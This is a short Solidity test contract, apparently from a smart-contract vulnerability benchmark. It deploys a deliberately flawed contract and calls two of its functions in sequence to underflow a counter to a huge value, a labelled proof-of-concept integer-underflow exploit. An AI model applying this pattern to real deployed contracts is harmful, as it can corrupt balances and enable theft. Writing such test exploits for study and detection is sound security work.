pragma solidity ^0.4.24;

import "../dataset/arithmetic/integer_overflow_multitx_multifunc_feasible.sol";

contract IntegerOverflowAttack {
    IntegerOverflowMultiTxMultiFuncFeasible public victim;

    constructor() public {
        victim = new IntegerOverflowMultiTxMultiFuncFeasible();
    }

    // Multi-tx, multi-func exploit: initialize then underflow count.
    function attack() public {
        victim.init();
        // count starts at 1; subtracting 2 underflows to a huge value.
        victim.run(2);
    }

    function currentCount() public view returns (uint256) {
        return victim.count();
    }
}
